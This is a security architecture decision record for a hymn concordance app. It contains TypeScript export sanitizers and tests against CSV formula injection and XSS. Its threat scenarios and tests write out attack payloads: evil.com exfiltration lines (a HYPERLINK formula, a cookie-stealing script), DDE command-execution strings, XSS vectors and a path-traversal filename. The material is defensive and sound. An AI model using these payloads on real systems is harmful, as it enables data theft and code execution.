# ADR-SEC-004: Export Security

## Status
Accepted

## Date
2026-01-24

## Context

The LiederKonkordanz application provides export functionality for:
- **CSV Export**: Concordance data, search results, hymn lists
- **HTML Export**: Formatted reports, printable concordance views
- **JSON Export**: Data backup and interchange

Export functionality presents security risks including:
- CSV injection (formula injection in spreadsheet applications)
- HTML injection leading to XSS when files are opened
- Information disclosure through metadata
- Malicious content propagation from stored data

## Threat Model

### Attack Surface
| Vector | Risk Level | Description |
|--------|------------|-------------|
| CSV Formula Injection | HIGH | Formulas executed when opened in Excel/Sheets |
| HTML Script Injection | HIGH | XSS when HTML export is opened in browser |
| Embedded JavaScript | MEDIUM | Scripts in exported HTML files |
| Metadata Leakage | LOW | System information in file metadata |
| Content Propagation | MEDIUM | Malicious stored content exported to other systems |

### Attack Scenarios

#### Scenario 1: CSV Formula Injection
```
Attacker stores hymn with name: "=HYPERLINK(\"http://evil.com?d=\"&A1,\"Click\")"
├── User exports concordance to CSV
├── User opens CSV in Microsoft Excel
├── Excel evaluates formula
└── Sensitive data exfiltrated or malicious link clicked
```

#### Scenario 2: HTML Script Injection
```
Attacker stores hymn with verse containing: "<script>document.location='http://evil.com?c='+document.cookie</script>"
├── User exports hymnbook to HTML
├── User opens HTML in browser
├── Script executes in local file context
└── Potential access to local file system or data exfiltration
```

#### Scenario 3: SVG-based XSS in HTML Export
```
Attacker stores content: "<svg onload='alert(1)'>"
├── HTML sanitizer allows SVG tags
├── Exported HTML contains malicious SVG
├── User opens file
└── JavaScript executes
```

## Decision

Implement comprehensive export sanitization with format-specific protections.

### Security Architecture

```
┌─────────────────────────────────────────────────────────────────┐
│                    Application Data                              │
│  (Hymns, References, Concordances)                               │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                 Content Sanitization Layer                       │
│  - Remove stored malicious content                               │
│  - Validate data before export                                   │
│  - Apply format-agnostic sanitization                            │
└─────────────────────────────────────────────────────────────────┘
                              │
                   ┌──────────┴──────────┐
                   ▼                     ▼
┌─────────────────────────┐  ┌─────────────────────────┐
│    CSV Export Handler   │  │   HTML Export Handler   │
│  - Formula prevention   │  │  - Script stripping     │
│  - Field escaping       │  │  - CSS sanitization     │
│  - Encoding validation  │  │  - Attribute filtering  │
└─────────────────────────┘  └─────────────────────────┘
                   │                     │
                   ▼                     ▼
┌─────────────────────────────────────────────────────────────────┐
│                 File Generation Layer                            │
│  - Content-Type headers                                          │
│  - Filename sanitization                                         │
│  - Metadata stripping                                            │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                    Download Trigger                              │
│  - Blob URL creation                                             │
│  - Secure download mechanism                                     │
│  - Cleanup after download                                        │
└─────────────────────────────────────────────────────────────────┘
```

## Implementation Guidelines

### 1. CSV Export Service

```typescript
// src/services/export/csv-export.service.ts

import { z } from 'zod';

/**
 * Secure CSV Export Service
 * Prevents formula injection and ensures proper encoding
 */

// Characters that trigger formula evaluation in spreadsheet applications
const FORMULA_TRIGGERS = ['=', '+', '-', '@', '\t', '\r', '\n'];

// Additional dangerous patterns
const DANGEROUS_PATTERNS = [
  /^DDE\s*\(/i,           // DDE (Dynamic Data Exchange)
  /^\|/,                   // Pipe (can trigger command execution)
  /^0x[0-9a-f]/i,         // Hex prefixes
];

export interface CSVExportOptions {
  filename: string;
  headers?: string[];
  includeHeaders?: boolean;
  delimiter?: ',' | ';' | '\t';
  encoding?: 'utf-8' | 'utf-16';
  includeBOM?: boolean;
}

export class SecureCSVExporter {
  private readonly DEFAULT_OPTIONS: Partial<CSVExportOptions> = {
    delimiter: ',',
    encoding: 'utf-8',
    includeHeaders: true,
    includeBOM: true
  };

  /**
   * Export data to CSV with formula injection prevention
   */
  export(
    data: Record<string, unknown>[],
    options: CSVExportOptions
  ): Blob {
    const opts = { ...this.DEFAULT_OPTIONS, ...options };

    if (data.length === 0) {
      throw new Error('No data to export');
    }

    // Validate filename
    const safeFilename = this.sanitizeFilename(opts.filename);

    // Determine headers
    const headers = opts.headers || Object.keys(data[0]);

    // Build CSV content
    const lines: string[] = [];

    // Add BOM for UTF-8 if requested (helps Excel recognize encoding)
    let content = opts.includeBOM && opts.encoding === 'utf-8' ? '\uFEFF' : '';

    // Add header row
    if (opts.includeHeaders) {
      lines.push(headers.map(h => this.escapeCSVField(h, opts.delimiter!)).join(opts.delimiter));
    }

    // Add data rows
    for (const row of data) {
      const values = headers.map(header => {
        const value = row[header];
        const stringValue = this.valueToString(value);
        return this.escapeCSVField(stringValue, opts.delimiter!);
      });
      lines.push(values.join(opts.delimiter));
    }

    content += lines.join('\r\n');

    // Create blob with appropriate MIME type
    const mimeType = opts.encoding === 'utf-16'
      ? 'text/csv;charset=utf-16'
      : 'text/csv;charset=utf-8';

    return new Blob([content], { type: mimeType });
  }

  /**
   * Escape a CSV field value with formula injection prevention
   */
  private escapeCSVField(value: string, delimiter: string): string {
    if (!value) return '""';

    let escaped = value;

    // Check for formula triggers
    const firstChar = escaped.charAt(0);
    if (FORMULA_TRIGGERS.includes(firstChar)) {
      // Prefix with single quote to prevent formula interpretation
      // And wrap in quotes
      escaped = "'" + escaped;
    }

    // Check for dangerous patterns
    for (const pattern of DANGEROUS_PATTERNS) {
      if (pattern.test(escaped)) {
        // Prefix with single quote
        escaped = "'" + escaped;
        break;
      }
    }

    // Check if quoting is needed
    const needsQuotes =
      escaped.includes(delimiter) ||
      escaped.includes('"') ||
      escaped.includes('\n') ||
      escaped.includes('\r') ||
      escaped !== value; // Was modified for formula prevention

    if (needsQuotes) {
      // Escape existing quotes by doubling them
      escaped = escaped.replace(/"/g, '""');
      // Wrap in quotes
      escaped = `"${escaped}"`;
    }

    return escaped;
  }

  /**
   * Convert value to safe string representation
   */
  private valueToString(value: unknown): string {
    if (value === null || value === undefined) {
      return '';
    }

    if (typeof value === 'string') {
      return this.sanitizeContent(value);
    }

    if (typeof value === 'number' || typeof value === 'boolean') {
      return String(value);
    }

    if (value instanceof Date) {
      return value.toISOString();
    }

    if (Array.isArray(value)) {
      return value.map(v => this.valueToString(v)).join('; ');
    }

    if (typeof value === 'object') {
      return JSON.stringify(value);
    }

    return String(value);
  }

  /**
   * Sanitize content to remove potentially dangerous characters
   */
  private sanitizeContent(content: string): string {
    return content
      // Remove null bytes
      .replace(/\x00/g, '')
      // Remove other control characters except newline, carriage return, tab
      .replace(/[\x01-\x08\x0B\x0C\x0E-\x1F\x7F]/g, '')
      // Limit length
      .substring(0, 32000);
  }

  /**
   * Sanitize filename for safe file system use
   */
  private sanitizeFilename(filename: string): string {
    let safe = filename
      // Remove path separators
      .replace(/[/\\]/g, '_')
      // Remove other dangerous characters
      .replace(/[<>:"|?*\x00-\x1F]/g, '_')
      // Remove leading/trailing dots and spaces
      .replace(/^[\s.]+|[\s.]+$/g, '')
      // Limit length
      .substring(0, 200);

    // Ensure .csv extension
    if (!safe.toLowerCase().endsWith('.csv')) {
      safe += '.csv';
    }

    // Fallback if empty
    if (safe === '.csv') {
      safe = 'export.csv';
    }

    return safe;
  }

  /**
   * Trigger download of exported file
   */
  download(blob: Blob, filename: string): void {
    const safeFilename = this.sanitizeFilename(filename);

    // Create object URL
    const url = URL.createObjectURL(blob);

    try {
      // Create download link
      const link = document.createElement('a');
      link.href = url;
      link.download = safeFilename;
      link.style.display = 'none';

      // Append, click, remove
      document.body.appendChild(link);
      link.click();
      document.body.removeChild(link);
    } finally {
      // Revoke URL after a delay to ensure download starts
      setTimeout(() => URL.revokeObjectURL(url), 10000);
    }
  }
}

export const csvExporter = new SecureCSVExporter();
```

### 2. HTML Export Service

```typescript
// src/services/export/html-export.service.ts

import DOMPurify from 'dompurify';

/**
 * Secure HTML Export Service
 * Generates safe, self-contained HTML documents
 */

export interface HTMLExportOptions {
  filename: string;
  title: string;
  includeStyles?: boolean;
  includeMetadata?: boolean;
}

// Strict DOMPurify configuration for HTML export
const HTML_EXPORT_CONFIG: DOMPurify.Config = {
  ALLOWED_TAGS: [
    // Structure
    'html', 'head', 'body', 'main', 'article', 'section', 'header', 'footer',
    'nav', 'aside', 'div', 'span',
    // Headings
    'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
    // Text
    'p', 'br', 'hr', 'pre', 'blockquote',
    // Lists
    'ul', 'ol', 'li', 'dl', 'dt', 'dd',
    // Tables
    'table', 'thead', 'tbody', 'tfoot', 'tr', 'th', 'td', 'caption', 'colgroup', 'col',
    // Formatting
    'b', 'i', 'u', 's', 'em', 'strong', 'small', 'sub', 'sup', 'mark',
    // Other safe elements
    'abbr', 'cite', 'code', 'time', 'address'
  ],
  ALLOWED_ATTR: [
    'class', 'id', 'lang', 'dir', 'title',
    'colspan', 'rowspan', 'headers', 'scope',
    'datetime', 'cite'
  ],
  // Forbid dangerous elements
  FORBID_TAGS: [
    'script', 'style', 'link', 'meta', 'object', 'embed', 'iframe', 'frame',
    'frameset', 'form', 'input', 'button', 'select', 'textarea', 'base',
    'applet', 'svg', 'math', 'canvas', 'audio', 'video', 'source', 'track',
    'template', 'slot', 'portal'
  ],
  // Forbid all event handlers
  FORBID_ATTR: [
    'onerror', 'onload', 'onclick', 'onmouseover', 'onmouseout', 'onmousedown',
    'onmouseup', 'onfocus', 'onblur', 'onchange', 'onsubmit', 'onreset',
    'onkeydown', 'onkeyup', 'onkeypress', 'ondrag', 'ondrop', 'onpaste',
    'oncopy', 'oncut', 'onscroll', 'onwheel', 'ontouchstart', 'ontouchend',
    'ontouchmove', 'onanimationstart', 'onanimationend', 'ontransitionend',
    'style', 'href', 'src', 'srcset', 'action', 'formaction', 'xlink:href',
    'data', 'poster', 'background'
  ],
  // No URI schemes except data for images
  ALLOWED_URI_REGEXP: /^$/,
  // Ensure complete sanitization
  WHOLE_DOCUMENT: false,
  RETURN_DOM: false,
  RETURN_DOM_FRAGMENT: false,
  FORCE_BODY: false,
  SANITIZE_DOM: true
};

// Safe CSS styles (inline, no external resources)
const SAFE_STYLES = `
  body {
    font-family: Georgia, 'Times New Roman', serif;
    line-height: 1.6;
    max-width: 800px;
    margin: 0 auto;
    padding: 20px;
    color: #333;
    background: #fff;
  }
  h1, h2, h3, h4, h5, h6 {
    color: #222;
    margin-top: 1.5em;
    margin-bottom: 0.5em;
  }
  h1 { font-size: 2em; border-bottom: 2px solid #333; padding-bottom: 0.3em; }
  h2 { font-size: 1.5em; }
  h3 { font-size: 1.25em; }
  table {
    border-collapse: collapse;
    width: 100%;
    margin: 1em 0;
  }
  th, td {
    border: 1px solid #ddd;
    padding: 8px;
    text-align: left;
  }
  th { background-color: #f5f5f5; }
  tr:nth-child(even) { background-color: #fafafa; }
  .hymn { margin-bottom: 2em; page-break-inside: avoid; }
  .hymn-number { font-weight: bold; color: #666; }
  .verse { margin: 1em 0; padding-left: 1em; }
  .verse-number { font-style: italic; color: #888; }
  .reference { font-size: 0.9em; color: #555; }
  @media print {
    body { max-width: none; }
    .no-print { display: none; }
  }
`;

export class SecureHTMLExporter {
  /**
   * Generate secure HTML document from hymnbook data
   */
  generateHymnbookHTML(
    hymnbook: ExportableHymnbook,
    options: HTMLExportOptions
  ): string {
    const parts: string[] = [];

    // DOCTYPE and HTML open
    parts.push('<!DOCTYPE html>');
    parts.push('<html lang="de">');

    // Head section (safe, no external resources)
    parts.push('<head>');
    parts.push('<meta charset="UTF-8">');
    parts.push(`<title>${this.escapeHTML(options.title)}</title>`);

    if (options.includeStyles) {
      parts.push(`<style>${SAFE_STYLES}</style>`);
    }

    parts.push('</head>');

    // Body section
    parts.push('<body>');
    parts.push(`<h1>${this.escapeHTML(hymnbook.title)}</h1>`);

    if (hymnbook.year) {
      parts.push(`<p><strong>Jahr:</strong> ${this.escapeHTML(String(hymnbook.year))}</p>`);
    }

    if (hymnbook.publisher) {
      parts.push(`<p><strong>Verlag:</strong> ${this.escapeHTML(hymnbook.publisher)}</p>`);
    }

    parts.push('<hr>');

    // Hymns
    for (const hymn of hymnbook.hymns) {
      parts.push(this.generateHymnHTML(hymn));
    }

    // Footer
    parts.push('<footer>');
    parts.push(`<p><small>Exportiert am ${new Date().toLocaleDateString('de-DE')}</small></p>`);
    parts.push('<p><small>Erstellt mit LiederKonkordanz</small></p>');
    parts.push('</footer>');

    parts.push('</body>');
    parts.push('</html>');

    const html = parts.join('\n');

    // Final sanitization pass
    return this.sanitizeCompleteHTML(html);
  }

  /**
   * Generate HTML for a single hymn
   */
  private generateHymnHTML(hymn: ExportableHymn): string {
    const parts: string[] = [];

    parts.push('<article class="hymn">');
    parts.push(`<h2><span class="hymn-number">${this.escapeHTML(String(hymn.number))}</span> ${this.escapeHTML(hymn.name)}</h2>`);

    if (hymn.author) {
      parts.push(`<p><em>Text: ${this.escapeHTML(hymn.author)}</em></p>`);
    }

    if (hymn.composer) {
      parts.push(`<p><em>Melodie: ${this.escapeHTML(hymn.composer)}</em></p>`);
    }

    // Verses
    for (const verse of hymn.verses) {
      parts.push(`<div class="verse">`);
      parts.push(`<span class="verse-number">${verse.number}.</span>`);
      for (const line of verse.lines) {
        parts.push(`<br>${this.escapeHTML(line)}`);
      }
      parts.push('</div>');
    }

    // References
    if (hymn.references.length > 0) {
      parts.push('<div class="references">');
      parts.push('<strong>Bibelstellen:</strong> ');
      const refs = hymn.references.map(ref =>
        this.escapeHTML(`${ref.book} ${ref.chapter}:${ref.verse}${ref.verseEnd ? '-' + ref.verseEnd : ''}`)
      );
      parts.push(refs.join('; '));
      parts.push('</div>');
    }

    parts.push('</article>');

    return parts.join('\n');
  }

  /**
   * Generate concordance table HTML
   */
  generateConcordanceHTML(
    concordance: ConcordanceEntry[],
    options: HTMLExportOptions
  ): string {
    const parts: string[] = [];

    parts.push('<!DOCTYPE html>');
    parts.push('<html lang="de">');
    parts.push('<head>');
    parts.push('<meta charset="UTF-8">');
    parts.push(`<title>${this.escapeHTML(options.title)}</title>`);

    if (options.includeStyles) {
      parts.push(`<style>${SAFE_STYLES}</style>`);
    }

    parts.push('</head>');
    parts.push('<body>');
    parts.push(`<h1>${this.escapeHTML(options.title)}</h1>`);

    parts.push('<table>');
    parts.push('<thead>');
    parts.push('<tr>');
    parts.push('<th>Bibelstelle</th>');
    parts.push('<th>Gesangbuch</th>');
    parts.push('<th>Liednummer</th>');
    parts.push('<th>Liedtitel</th>');
    parts.push('</tr>');
    parts.push('</thead>');
    parts.push('<tbody>');

    for (const entry of concordance) {
      parts.push('<tr>');
      parts.push(`<td>${this.escapeHTML(entry.bibleReference)}</td>`);
      parts.push(`<td>${this.escapeHTML(entry.hymnbook)}</td>`);
      parts.push(`<td>${this.escapeHTML(String(entry.hymnNumber))}</td>`);
      parts.push(`<td>${this.escapeHTML(entry.hymnTitle)}</td>`);
      parts.push('</tr>');
    }

    parts.push('</tbody>');
    parts.push('</table>');

    parts.push('<footer>');
    parts.push(`<p><small>Exportiert am ${new Date().toLocaleDateString('de-DE')}</small></p>`);
    parts.push('</footer>');

    parts.push('</body>');
    parts.push('</html>');

    const html = parts.join('\n');
    return this.sanitizeCompleteHTML(html);
  }

  /**
   * Escape HTML special characters
   */
  private escapeHTML(text: string): string {
    const div = document.createElement('div');
    div.textContent = text;
    return div.innerHTML;
  }

  /**
   * Final sanitization of complete HTML document
   */
  private sanitizeCompleteHTML(html: string): string {
    // Extract body content for sanitization
    const bodyMatch = html.match(/<body[^>]*>([\s\S]*?)<\/body>/i);
    if (!bodyMatch) {
      return '<!DOCTYPE html><html><body><p>Error generating export</p></body></html>';
    }

    const bodyContent = bodyMatch[1];
    const sanitizedBody = DOMPurify.sanitize(bodyContent, HTML_EXPORT_CONFIG);

    // Rebuild document with sanitized body
    return html.replace(
      /<body[^>]*>[\s\S]*?<\/body>/i,
      `<body>${sanitizedBody}</body>`
    );
  }

  /**
   * Export HTML to file
   */
  export(html: string, filename: string): void {
    const safeFilename = this.sanitizeFilename(filename);

    // Create blob
    const blob = new Blob([html], { type: 'text/html;charset=utf-8' });

    // Create download
    const url = URL.createObjectURL(blob);
    const link = document.createElement('a');
    link.href = url;
    link.download = safeFilename;
    link.style.display = 'none';

    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);

    setTimeout(() => URL.revokeObjectURL(url), 10000);
  }

  /**
   * Sanitize filename
   */
  private sanitizeFilename(filename: string): string {
    let safe = filename
      .replace(/[/\\<>:"|?*\x00-\x1F]/g, '_')
      .replace(/^[\s.]+|[\s.]+$/g, '')
      .substring(0, 200);

    if (!safe.toLowerCase().endsWith('.html')) {
      safe += '.html';
    }

    return safe || 'export.html';
  }
}

// Type definitions
interface ExportableHymnbook {
  title: string;
  year?: number;
  publisher?: string;
  hymns: ExportableHymn[];
}

interface ExportableHymn {
  number: number;
  name: string;
  author?: string;
  composer?: string;
  verses: { number: number; lines: string[] }[];
  references: { book: string; chapter: number; verse: number; verseEnd?: number }[];
}

interface ConcordanceEntry {
  bibleReference: string;
  hymnbook: string;
  hymnNumber: number;
  hymnTitle: string;
}

export const htmlExporter = new SecureHTMLExporter();
```

### 3. JSON Export Service

```typescript
// src/services/export/json-export.service.ts

import { z } from 'zod';

/**
 * Secure JSON Export Service
 * Validates and sanitizes data before export
 */

export interface JSONExportOptions {
  filename: string;
  pretty?: boolean;
  includeMetadata?: boolean;
}

export class SecureJSONExporter {
  /**
   * Export data to JSON with validation
   */
  export<T extends z.ZodType>(
    data: z.infer<T>,
    schema: T,
    options: JSONExportOptions
  ): Blob {
    // Validate data against schema
    const validation = schema.safeParse(data);
    if (!validation.success) {
      throw new Error(`Data validation failed: ${validation.error.message}`);
    }

    // Build export object
    const exportData: ExportWrapper<z.infer<T>> = {
      version: '1.0',
      exportedAt: new Date().toISOString(),
      application: 'LiederKonkordanz',
      data: validation.data
    };

    if (options.includeMetadata) {
      exportData.metadata = {
        itemCount: this.countItems(validation.data),
        exportedBy: 'user'
      };
    }

    // Serialize with optional pretty printing
    const json = options.pretty
      ? JSON.stringify(exportData, null, 2)
      : JSON.stringify(exportData);

    // Create blob
    return new Blob([json], { type: 'application/json;charset=utf-8' });
  }

  /**
   * Download JSON export
   */
  download(blob: Blob, filename: string): void {
    const safeFilename = this.sanitizeFilename(filename);

    const url = URL.createObjectURL(blob);
    const link = document.createElement('a');
    link.href = url;
    link.download = safeFilename;
    link.style.display = 'none';

    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);

    setTimeout(() => URL.revokeObjectURL(url), 10000);
  }

  private countItems(data: unknown): number {
    if (Array.isArray(data)) {
      return data.length;
    }
    if (typeof data === 'object' && data !== null) {
      return Object.keys(data).length;
    }
    return 1;
  }

  private sanitizeFilename(filename: string): string {
    let safe = filename
      .replace(/[/\\<>:"|?*\x00-\x1F]/g, '_')
      .replace(/^[\s.]+|[\s.]+$/g, '')
      .substring(0, 200);

    if (!safe.toLowerCase().endsWith('.json')) {
      safe += '.json';
    }

    return safe || 'export.json';
  }
}

interface ExportWrapper<T> {
  version: string;
  exportedAt: string;
  application: string;
  data: T;
  metadata?: {
    itemCount: number;
    exportedBy: string;
  };
}

export const jsonExporter = new SecureJSONExporter();
```

## Security Testing Requirements

### Unit Tests

```typescript
// src/services/export/__tests__/csv-export.test.ts

describe('SecureCSVExporter', () => {
  describe('Formula Injection Prevention', () => {
    const testCases = [
      { input: '=SUM(A1:A10)', description: 'SUM formula' },
      { input: '+SUM(A1:A10)', description: 'Plus-prefixed formula' },
      { input: '-SUM(A1:A10)', description: 'Minus-prefixed formula' },
      { input: '@SUM(A1:A10)', description: 'At-prefixed formula' },
      { input: '=HYPERLINK("http://evil.com","Click")', description: 'HYPERLINK formula' },
      { input: '=cmd|"/C calc"!A0', description: 'DDE attack' },
      { input: 'DDE ("cmd";"/c calc";"test")', description: 'DDE function' },
      { input: '|calc', description: 'Pipe command' },
    ];

    test.each(testCases)('should escape $description', ({ input }) => {
      const exporter = new SecureCSVExporter();
      const blob = exporter.export(
        [{ value: input }],
        { filename: 'test.csv', headers: ['value'] }
      );

      const text = await blob.text();
      // Should not start with formula trigger
      expect(text).not.toMatch(/^"?[=+\-@]/m);
      // Should be prefixed with quote for safety
      expect(text).toContain("'");
    });

    it('should handle multi-line content safely', () => {
      const exporter = new SecureCSVExporter();
      const blob = exporter.export(
        [{ value: 'Line1\nLine2\rLine3' }],
        { filename: 'test.csv' }
      );

      const text = await blob.text();
      // Should be quoted
      expect(text).toMatch(/".*\n.*"/);
    });

    it('should escape quote characters', () => {
      const exporter = new SecureCSVExporter();
      const blob = exporter.export(
        [{ value: 'Test "quoted" value' }],
        { filename: 'test.csv' }
      );

      const text = await blob.text();
      expect(text).toContain('""');
    });
  });

  describe('File Generation', () => {
    it('should include UTF-8 BOM when requested', async () => {
      const exporter = new SecureCSVExporter();
      const blob = exporter.export(
        [{ value: 'Test' }],
        { filename: 'test.csv', includeBOM: true }
      );

      const buffer = await blob.arrayBuffer();
      const bytes = new Uint8Array(buffer);
      expect(bytes[0]).toBe(0xEF);
      expect(bytes[1]).toBe(0xBB);
      expect(bytes[2]).toBe(0xBF);
    });

    it('should sanitize filename', () => {
      const exporter = new SecureCSVExporter();

      // Trigger download to test filename sanitization
      // (In unit tests, mock the download)
      const safeFilename = exporter['sanitizeFilename']('../../../etc/passwd.csv');
      expect(safeFilename).not.toContain('..');
      expect(safeFilename).not.toContain('/');
    });
  });
});

// src/services/export/__tests__/html-export.test.ts

describe('SecureHTMLExporter', () => {
  describe('XSS Prevention', () => {
    it('should strip script tags', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({
        hymns: [{
          name: '<script>alert("XSS")</script>Test',
          verses: []
        }]
      });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).not.toContain('<script');
      expect(html).not.toContain('alert');
    });

    it('should strip event handlers', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({
        hymns: [{
          name: '<div onmouseover="alert(1)">Test</div>',
          verses: []
        }]
      });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).not.toContain('onmouseover');
      expect(html).not.toContain('alert');
    });

    it('should strip SVG with scripts', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({
        hymns: [{
          name: '<svg onload="alert(1)"><circle></circle></svg>Test',
          verses: []
        }]
      });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).not.toContain('<svg');
      expect(html).not.toContain('onload');
    });

    it('should strip javascript: URLs', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({
        hymns: [{
          name: '<a href="javascript:alert(1)">Click</a>',
          verses: []
        }]
      });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).not.toContain('javascript:');
      expect(html).not.toContain('href=');
    });

    it('should strip data: URLs', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({
        hymns: [{
          name: '<img src="data:text/html,<script>alert(1)</script>">',
          verses: []
        }]
      });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).not.toContain('data:');
      expect(html).not.toContain('src=');
    });

    it('should strip style attributes', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({
        hymns: [{
          name: '<div style="background:url(javascript:alert(1))">Test</div>',
          verses: []
        }]
      });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).not.toContain('style=');
    });
  });

  describe('Safe HTML Generation', () => {
    it('should properly escape text content', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({
        title: '<Test & "Hymnbook">',
        hymns: []
      });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).toContain('&lt;Test');
      expect(html).toContain('&amp;');
      expect(html).toContain('&quot;');
    });

    it('should generate valid HTML structure', () => {
      const exporter = new SecureHTMLExporter();
      const hymnbook = createTestHymnbook({ hymns: [] });

      const html = exporter.generateHymnbookHTML(hymnbook, {
        filename: 'test.html',
        title: 'Test'
      });

      expect(html).toMatch(/^<!DOCTYPE html>/);
      expect(html).toContain('<html');
      expect(html).toContain('</html>');
      expect(html).toContain('<head>');
      expect(html).toContain('<body>');
    });
  });
});
```

### Integration Tests

```typescript
// src/services/export/__tests__/export.integration.test.ts

describe('Export Integration', () => {
  it('should produce CSV that is safe to open in Excel', async () => {
    const exporter = new SecureCSVExporter();
    const data = [
      { name: '=SUM(A1)', value: 'Normal' },
      { name: 'Test', value: '+1234' },
    ];

    const blob = exporter.export(data, {
      filename: 'test.csv',
      headers: ['name', 'value']
    });

    const text = await blob.text();

    // Parse CSV and verify no formulas execute
    const lines = text.split('\r\n').filter(l => l);
    expect(lines.length).toBe(3); // Header + 2 data rows

    // Formula-like content should be quoted and prefixed
    expect(lines[1]).toMatch(/^"'/);
    expect(lines[2]).toMatch(/"'/);
  });

  it('should produce HTML that is safe to open in browser', async () => {
    const exporter = new SecureHTMLExporter();
    const hymnbook = await loadTestHymnbookWithMaliciousContent();

    const html = exporter.generateHymnbookHTML(hymnbook, {
      filename: 'test.html',
      title: 'Test',
      includeStyles: true
    });

    // Verify no executable content
    expect(html).not.toMatch(/<script/i);
    expect(html).not.toMatch(/javascript:/i);
    expect(html).not.toMatch(/on\w+=/i);
    expect(html).not.toMatch(/<iframe/i);
    expect(html).not.toMatch(/<object/i);
    expect(html).not.toMatch(/<embed/i);
  });
});
```

## Consequences

### Positive
- CSV exports are safe to open in spreadsheet applications
- HTML exports contain no executable code
- All content is sanitized before export
- Filenames are safe for all operating systems
- Clear separation between data and presentation

### Negative
- Some legitimate content may be modified (formula-like text prefixed)
- No dynamic features in HTML exports
- Limited formatting options

### Mitigation of Negatives
- Clear documentation about export behavior
- Preview functionality before download
- Warning messages for modified content

## References

- CSV Injection: https://owasp.org/www-community/attacks/CSV_Injection
- DOMPurify: https://github.com/cure53/DOMPurify
- CWE-1236: Improper Neutralization of Formula Elements in a CSV File: https://cwe.mitre.org/data/definitions/1236.html
